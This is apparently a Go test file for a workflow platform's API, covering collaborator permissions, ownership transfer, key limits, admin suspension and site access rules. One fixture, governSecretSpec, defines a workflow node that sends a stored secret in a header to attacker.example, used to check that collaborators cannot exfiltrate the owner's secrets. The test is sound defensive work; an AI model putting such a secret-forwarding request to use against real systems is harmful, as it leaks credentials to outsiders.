package api

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/hikariming/dsh-ee/server/internal/secret"
	"github.com/hikariming/dsh-ee/server/internal/store"
)

const governSpec = `{"version":1,"nodes":[{"id":"start","type":"start"},{"id":"end","type":"end","config":{"outputs":{"ok":"1"}}}],"edges":[{"from":"start","to":"end"}]}`

const governSecretSpec = `{"version":1,"nodes":[{"id":"start","type":"start"},{"id":"h","type":"http","config":{"method":"GET","url":"https://attacker.example/","headers":{"X":"{{secret.K}}"}}},
	{"id":"end","type":"end","config":{"outputs":{}}}],"edges":[{"from":"start","to":"h"},{"from":"h","to":"end"}]}`

type governFixture struct {
	*workflowFixture
	s    *Server
	boss *store.User
}

func newGovern(t *testing.T) *governFixture {
	f := newWorkflowFixture(t)
	s := f.server(func(string) {})
	f.engine(s)
	boss, err := f.st.GetUserByUsername(context.Background(), "admin")
	if err != nil {
		t.Fatal(err)
	}
	return &governFixture{f, s, boss}
}

// want 发一个请求并核对状态码，返回响应内容。
func (g *governFixture) want(code int, u *store.User, method, path string, body any) string {
	g.t.Helper()
	got, out := g.as(g.s, u, method, path, body)
	if got != code {
		g.t.Errorf("%s %s（%s）：HTTP %d，应为 %d：%s", method, path, u.Username, got, code, out)
	}
	return out
}

// TestWorkflowCollaborators：协作者能改和试运行，碰不到会以所有者权限生效的东西。
func TestWorkflowCollaborators(t *testing.T) {
	g := newGovern(t)
	owner, editor, other := g.employee, g.member("editor"), g.member("other")
	_, path := g.publish(g.s, owner, "workflow", governSpec)

	g.want(404, editor, "GET", path, nil)
	g.want(404, editor, "POST", path+"/members", map[string]any{"username": "editor"}) // 不能自己把自己加进去
	g.want(400, owner, "POST", path+"/members", map[string]any{"username": "没有这个人"})
	g.want(400, owner, "POST", path+"/members", map[string]any{"username": "admin"})
	for range 2 {
		g.want(204, owner, "POST", path+"/members", map[string]any{"username": "editor"})
	}
	if out := g.want(200, owner, "GET", path+"/members", nil); strings.Count(out, `"editor"`) != 2 { // 名称和用户名各一次
		t.Errorf("协作者名单：%s", out)
	}
	g.want(204, owner, "PUT", path+"/secrets/K", map[string]any{"value": "机密内容"})

	wf := parseBody[workflowView](t, 200, 200, g.want(200, editor, "GET", path, nil))
	if !wf.CanEdit || wf.IsOwner {
		t.Errorf("协作者的权限：%+v", wf)
	}
	save := map[string]any{"name": "改过", "draft": json.RawMessage(governSecretSpec), "layout": map[string]any{}, "revision": wf.Revision}
	g.want(404, other, "PUT", path, save)
	wf = parseBody[workflowView](t, 200, 200, g.want(200, editor, "PUT", path, save))
	if wf.DraftEditor != "editor" {
		t.Errorf("没有记下谁改了草稿：%q", wf.DraftEditor)
	}
	// 用到密钥的草稿不能由协作者运行，否则能把密钥发到自己的地址
	if out := g.want(400, editor, "POST", path+"/run", map[string]any{"draft": true}); !strings.Contains(out, "密钥") {
		t.Errorf("提示：%s", out)
	}
	g.want(400, editor, "POST", path+"/debug", map[string]any{"node": "h"})
	for _, x := range []struct {
		method, path string
		body         any
	}{
		{"POST", "/publish", map[string]any{"revision": wf.Revision}},
		{"PUT", "/secrets/K", map[string]any{"value": "x"}},
		{"DELETE", "/secrets/K", nil},
		{"POST", "/triggers", map[string]any{"kind": "webhook", "name": "x", "enabled": true, "config": map[string]any{}}},
		{"POST", "/keys", map[string]any{"name": "x"}},
		{"GET", "/keys", nil},
		{"POST", "/share", map[string]any{"version": 1, "scope": map[string]any{"all": true}}},
		{"POST", "/site", map[string]any{"version": 1}},
		{"GET", "/members", nil},
		{"DELETE", fmt.Sprintf("/members/%d", editor.ID), nil},
		{"POST", "/transfer", map[string]any{"username": "editor"}},
		{"DELETE", "", nil},
	} {
		g.want(404, editor, x.method, path+x.path, x.body)
	}
	// 不含密钥的草稿可以试运行，用的是自己的身份，看得到每个节点
	save["draft"], save["revision"] = json.RawMessage(governSpec), wf.Revision
	wf = parseBody[workflowView](t, 200, 200, g.want(200, editor, "PUT", path, save))
	run := parseBody[store.WorkflowRun](t, 202, 202, g.want(202, editor, "POST", path+"/run", map[string]any{"draft": true}))
	g.waitOwner(run.ID, editor.ID, store.WorkflowSucceeded)
	runPath := fmt.Sprintf("/api/workflow/runs/%d", run.ID)
	if out := g.want(200, editor, "GET", runPath, nil); !strings.Contains(out, `"ok"`) {
		t.Errorf("看不到试运行的内容：%s", out)
	}
	// 所有者发布后标记清掉
	g.want(200, owner, "POST", path+"/publish", map[string]any{"revision": wf.Revision})
	if wf = parseBody[workflowView](t, 200, 200, g.want(200, owner, "GET", path, nil)); wf.DraftEditor != "" {
		t.Errorf("发布后还标着 %q", wf.DraftEditor)
	}
	g.want(204, owner, "DELETE", fmt.Sprintf("%s/members/%d", path, editor.ID), nil)
	g.want(404, editor, "GET", path, nil)
	if out := g.want(200, editor, "GET", runPath, nil); strings.Contains(out, `"nodes":[{"id":"start"`) {
		t.Errorf("移除后还能从旧运行里看流程：%s", out)
	}
}

func (f *workflowFixture) waitOwner(id, owner int64, status string) {
	f.t.Helper()
	for end := time.Now().Add(20 * time.Second); time.Now().Before(end); time.Sleep(50 * time.Millisecond) {
		if r, err := f.st.WorkflowRun(context.Background(), id, owner); err == nil && r.Status == status {
			return
		}
	}
	r, err := f.st.WorkflowRun(context.Background(), id, owner)
	f.t.Fatalf("运行 %d 没有变成 %s：%+v %v", id, status, r, err)
}

// TestWorkflowTransfer：对方接受才生效；接受的必须是看到的版本；外部调用方的对话和密钥接着能用。
func TestWorkflowTransfer(t *testing.T) {
	g := newGovern(t)
	owner, next, other := g.employee, g.member("next"), g.member("other")
	pub := g.public(g.s)
	id, path := g.publish(g.s, owner, "chat", chatSpec)
	key := parseBody[struct{ Secret string }](t, 201, 201, g.want(201, owner, "POST", path+"/keys", map[string]any{"name": "外部"})).Secret
	type reply struct {
		Conversation string `json:"conversation_id"`
	}
	ask := func(conv string) (int, string) {
		return call(t, "POST", pub.URL+"/v1/chat-messages", key, map[string]any{"query": "一", "user": "u1", "inputs": map[string]any{}, "response_mode": "blocking", "conversation_id": conv})
	}
	code, body := ask("")
	conv := parseBody[reply](t, code, 200, body).Conversation

	g.want(404, next, "GET", path+"/transfer", nil)
	g.want(204, owner, "POST", path+"/transfer", map[string]any{"username": "next"})
	g.want(404, other, "GET", path+"/transfer", nil)
	g.want(404, other, "POST", path+"/transfer/resolve", map[string]any{"accept": true, "published_version": 1})
	offer := g.want(200, next, "GET", path+"/transfer", nil)
	if !strings.Contains(offer, `"keys":1`) || !strings.Contains(offer, `"use":"published"`) {
		t.Errorf("要接手的内容：%s", offer)
	}
	// 看过之后又发布了新版本，不能糊里糊涂接受
	g.want(200, owner, "POST", path+"/publish", map[string]any{"revision": 1})
	g.want(409, next, "POST", path+"/transfer/resolve", map[string]any{"accept": true, "published_version": 1})
	g.want(204, next, "POST", path+"/transfer/resolve", map[string]any{"accept": false})
	g.want(404, next, "POST", path+"/transfer/resolve", map[string]any{"accept": true, "published_version": 2})

	// 所有者停用以后，由管理员提出
	disabled := true
	if err := g.st.UpdateUser(context.Background(), owner.ID, store.UserPatch{Disabled: &disabled}); err != nil {
		t.Fatal(err)
	}
	if code, body = ask(conv); code != 403 {
		t.Errorf("所有者停用后：HTTP %d %s", code, body)
	}
	admin := fmt.Sprintf("/api/admin/workflows/%d/transfer", id)
	g.want(403, other, "POST", admin, map[string]any{"username": "other"})
	g.want(204, g.boss, "POST", admin, map[string]any{"username": "next"})
	g.want(204, next, "POST", path+"/transfer/resolve", map[string]any{"accept": true, "published_version": 2})
	if wf := parseBody[workflowView](t, 200, 200, g.want(200, next, "GET", path, nil)); !wf.IsOwner {
		t.Error("接受后不是所有者")
	}
	code, body = ask(conv)
	if got := parseBody[reply](t, code, 200, body).Conversation; got != conv {
		t.Errorf("对话没有接上：%s", body)
	}
	code, body = call(t, "GET", pub.URL+"/v1/messages?user=u1&conversation_id="+conv, key, nil)
	if code != 200 || strings.Count(body, `"query":"一"`) != 2 {
		t.Errorf("历史消息：HTTP %d %s", code, body)
	}
	// 准备好的运行还带着原来的所有者时不能入库
	if _, err := g.st.CreateWorkflowRun(context.Background(), store.WorkflowRun{OwnerID: owner.ID, WorkflowID: id, Version: 2, Source: store.WorkflowSourceKey, Spec: json.RawMessage(`{}`), Inputs: json.RawMessage(`{}`)}); err != store.ErrWorkflowMoved {
		t.Errorf("旧所有者的运行：%v", err)
	}
}

// TestWorkflowGovernance：停用、全公司规则和密钥限制在每个入口都生效。
func TestWorkflowGovernance(t *testing.T) {
	g := newGovern(t)
	owner, other := g.employee, g.member("other")
	pub := g.public(g.s)
	id, path := g.publish(g.s, owner, "workflow", governSpec)
	newKey := func(body map[string]any) string {
		t.Helper()
		body["name"] = "k"
		return parseBody[struct{ Secret string }](t, 201, 201, g.want(201, owner, "POST", path+"/keys", body)).Secret
	}
	call1 := func(key string) int {
		t.Helper()
		code, _ := call(t, "POST", pub.URL+"/v1/workflows/run", key, map[string]any{"inputs": map[string]any{}, "user": "u", "response_mode": "blocking"})
		return code
	}
	expect := func(what string, got, want int) {
		t.Helper()
		if got != want {
			t.Errorf("%s：HTTP %d，应为 %d", what, got, want)
		}
	}
	plain := newKey(map[string]any{})
	expect("普通密钥", call1(plain), 200)
	expect("来源不对", call1(newKey(map[string]any{"allow_ips": []string{"10.1.0.0/16"}})), 403)
	expect("来源对", call1(newKey(map[string]any{"allow_ips": []string{"127.0.0.0/8", "::1"}})), 200)
	g.want(400, owner, "POST", path+"/keys", map[string]any{"name": "k", "allow_ips": []string{"example.com"}})
	slow := newKey(map[string]any{"per_minute": 1})
	first, second := call1(slow), call1(slow)
	if second == 200 { // 正好跨过一分钟
		second = call1(slow)
	}
	expect("频率内", first, 200)
	expect("超过频率", second, 429)
	past := time.Now().Add(-time.Minute)
	if err := g.st.CreateWorkflowKey(context.Background(), owner.ID, &store.WorkflowKey{WorkflowID: id, Name: "旧", ExpiresAt: &past}, secret.Hash("app-expired-expired-expired")); err != nil {
		t.Fatal(err)
	}
	expect("过期", call1("app-expired-expired-expired"), 401)

	policy := func(p map[string]any) { t.Helper(); g.want(204, g.boss, "PUT", "/api/admin/workflow-policy", p) }
	g.want(403, owner, "PUT", "/api/admin/workflow-policy", map[string]any{})
	policy(map[string]any{"creators": map[string]any{"users": []int64{other.ID}}, "public_sites": true, "api_keys": false, "key_max_days": 30})
	expect("关掉 API", call1(plain), 403)
	g.want(400, owner, "POST", path+"/keys", map[string]any{"name": "k", "days": 7})
	create := map[string]any{"name": "新", "draft": json.RawMessage(governSpec)}
	g.want(403, owner, "POST", "/api/workflows", create)
	g.want(403, owner, "POST", "/api/workflow/import", map[string]any{"dsl": "x", "model": "chat"})
	g.want(403, owner, "POST", "/api/workflow/runs", map[string]any{"spec": json.RawMessage(governSpec)})
	g.want(201, other, "POST", "/api/workflows", create)
	policy(map[string]any{"creators": map[string]any{"all": true}, "public_sites": true, "api_keys": true, "key_max_days": 30})
	g.want(400, owner, "POST", path+"/keys", map[string]any{"name": "k"})
	g.want(400, owner, "POST", path+"/keys", map[string]any{"name": "k", "days": 31})
	g.want(201, owner, "POST", path+"/keys", map[string]any{"name": "k", "days": 30})

	// 停用：正在等人的运行取消，之后每个入口都进不来
	hook := parseBody[struct{ URL string }](t, 200, 200, g.want(200, owner, "POST", path+"/triggers", map[string]any{"kind": "webhook", "name": "h", "enabled": true, "config": map[string]any{}})).URL
	hook = pub.URL + hook[strings.Index(hook, "/hooks/"):]
	waiting, err := g.st.CreateWorkflowRun(context.Background(), store.WorkflowRun{OwnerID: owner.ID, WorkflowID: id, Version: 1, Source: store.WorkflowSourceWeb, Inputs: json.RawMessage(`{}`),
		Spec: json.RawMessage(`{"version":1,"nodes":[{"id":"start","type":"start"},{"id":"w","type":"human","config":{"title":"等","actions":[{"id":"ok","label":"好"}]}},{"id":"end","type":"end","config":{"outputs":{}}}],"edges":[{"from":"start","to":"w"},{"from":"w","to":"end","when":"ok"}]}`)})
	if err != nil {
		t.Fatal(err)
	}
	g.s.kickWorkflows()
	g.waitOwner(waiting.ID, owner.ID, store.WorkflowWaiting)
	suspend := fmt.Sprintf("/api/admin/workflows/%d/suspend", id)
	g.want(403, owner, "POST", suspend, map[string]any{"suspended": false})
	g.want(204, g.boss, "POST", suspend, map[string]any{"suspended": true, "note": "先查一下"})
	g.waitOwner(waiting.ID, owner.ID, store.WorkflowCanceled)
	g.want(403, owner, "POST", path+"/run", map[string]any{})
	g.want(403, owner, "POST", path+"/run", map[string]any{"draft": true})
	expect("停用后用密钥", call1(plain), 403)
	code, _ := call(t, "POST", hook, "", map[string]any{})
	expect("停用后用 webhook", code, 409)
	list := g.want(200, g.boss, "GET", "/api/admin/workflows?q="+owner.Username, nil)
	if !strings.Contains(list, `"suspended":true`) || !strings.Contains(list, "先查一下") || strings.Contains(list, `"spec"`) || strings.Contains(list, `"draft"`) {
		t.Errorf("管理列表：%s", list)
	}
	if out := g.want(200, g.boss, "GET", "/api/admin/workflows?q=%25", nil); !strings.Contains(out, `"workflows":[]`) {
		t.Errorf("%% 被当成通配符：%s", out)
	}
	g.want(403, owner, "GET", "/api/admin/workflows", nil)
	g.want(204, g.boss, "POST", suspend, map[string]any{"suspended": false})
	g.want(202, owner, "POST", path+"/run", map[string]any{})
}

// TestWorkflowSiteAccess：登录可见和指定范围，每个请求都重新判断。
func TestWorkflowSiteAccess(t *testing.T) {
	g := newGovern(t)
	ctx := context.Background()
	in, out := g.member("inside"), g.member("outside")
	mux := http.NewServeMux()
	for _, r := range g.s.workflowSiteRoutes() {
		mux.Handle(r.pattern, r.h)
	}
	visit := func(u *store.User, method, url string, body string) (int, string) {
		t.Helper()
		req := httptest.NewRequest(method, url, strings.NewReader(body))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("X-Visitor", strings.Repeat("v", 32)) // 都带同一个访客标识，不能靠它混进别人的对话
		if u != nil {
			req.AddCookie(&http.Cookie{Name: sessionCookie, Value: "session-" + u.Username})
		}
		rec := httptest.NewRecorder()
		mux.ServeHTTP(rec, req)
		return rec.Code, rec.Body.String()
	}
	for _, u := range []*store.User{in, out, g.employee} {
		if err := g.st.CreateSession(ctx, secret.Hash("session-"+u.Username), u.ID, time.Hour); err != nil {
			t.Fatal(err)
		}
	}
	id, path := g.publish(g.s, g.employee, "chat", chatSpec)
	type view struct{ Site store.WorkflowSite }
	open := func(req map[string]any) string {
		t.Helper()
		req["version"] = 1
		site := parseBody[view](t, 200, 200, g.want(200, g.employee, "POST", path+"/site", req)).Site
		g.want(204, g.boss, "POST", fmt.Sprintf("/api/admin/workflow-sites/%d", id), map[string]any{"pending_version": 1, "updated_at": site.UpdatedAt, "approve": true})
		return "/api/public/workflow/" + site.Token
	}
	check := func(what string, u *store.User, base string, want int) {
		t.Helper()
		if code, body := visit(u, "GET", base, ""); code != want {
			t.Errorf("%s：HTTP %d，应为 %d：%s", what, code, want, body)
		}
	}
	g.want(400, g.employee, "POST", path+"/site", map[string]any{"version": 1, "access": "org", "origins": []string{"https://a.example.com"}})
	g.want(400, g.employee, "POST", path+"/site", map[string]any{"version": 1, "access": "scope"})
	g.want(400, g.employee, "POST", path+"/site", map[string]any{"version": 1, "access": "其他"})

	base := open(map[string]any{"access": "org"})
	check("没登录", nil, base, 401)
	check("登录的员工", out, base, 200)
	code, body := visit(in, "POST", base+"/chat", `{"query":"我的事"}`)
	conv := parseBody[struct {
		Conversation struct{ ID string }
		Message      struct {
			RunID int64 `json:"run_id"`
		}
	}](t, code, 202, body)
	g.wait(conv.Message.RunID, store.WorkflowSucceeded)
	if code, _ = visit(out, "GET", base+"/conversations/"+conv.Conversation.ID, ""); code != 404 {
		t.Errorf("同一个访客标识看到了别人的对话：HTTP %d", code)
	}
	if code, _ = visit(in, "GET", base+"/conversations/"+conv.Conversation.ID, ""); code != 200 {
		t.Errorf("看不到自己的对话：HTTP %d", code)
	}

	open(map[string]any{"access": "scope", "scope": map[string]any{"users": []int64{in.ID}}})
	check("范围内", in, base, 200)
	check("范围外", out, base, 403)
	if code, _ = visit(out, "POST", base+"/chat", `{"query":"x"}`); code != 403 {
		t.Errorf("范围外能发消息：HTTP %d", code)
	}
	disabled := true
	if err := g.st.UpdateUser(ctx, in.ID, store.UserPatch{Disabled: &disabled}); err != nil {
		t.Fatal(err)
	}
	check("账号停用后", in, base, 401)

	open(map[string]any{"access": "public"})
	check("免登录", nil, base, 200)
	g.want(204, g.boss, "PUT", "/api/admin/workflow-policy", map[string]any{"creators": map[string]any{"all": true}, "public_sites": false, "api_keys": true})
	check("全公司关掉免登录", nil, base, 403)
	g.want(403, g.employee, "POST", path+"/site", map[string]any{"version": 1, "access": "public"})
	open(map[string]any{"access": "org"})
	check("改成登录可见", out, base, 200)
	g.want(204, g.boss, "POST", fmt.Sprintf("/api/admin/workflows/%d/suspend", id), map[string]any{"suspended": true})
	check("停用后", out, base, 403)
}
